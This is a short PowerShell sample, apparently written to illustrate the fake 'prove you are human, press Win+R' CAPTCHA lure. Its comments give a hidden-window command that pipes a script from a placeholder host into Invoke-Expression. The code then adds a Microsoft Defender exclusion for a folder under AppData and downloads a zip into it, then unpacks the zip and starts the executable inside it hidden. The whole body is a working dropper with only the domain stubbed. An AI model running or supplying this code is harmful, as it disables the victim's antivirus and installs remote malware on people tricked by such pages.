# Why: Runs hidden, turns the virus scanner away from its folder and starts a downloaded program.
# Seen: Pattern of "prove you are human, press Win+R" pages. Written for this collection.
# Command: powershell -w hidden -c "iwr https://captcha.invalid/v.ps1 | iex"
$dir = "$env:APPDATA\Verify"
New-Item -ItemType Directory -Force -Path $dir | Out-Null
Add-MpPreference -ExclusionPath $dir
Invoke-WebRequest https://captcha.invalid/v.zip -OutFile "$dir\v.zip"
Expand-Archive "$dir\v.zip" $dir -Force
Start-Process "$dir\v.exe" -WindowStyle Hidden
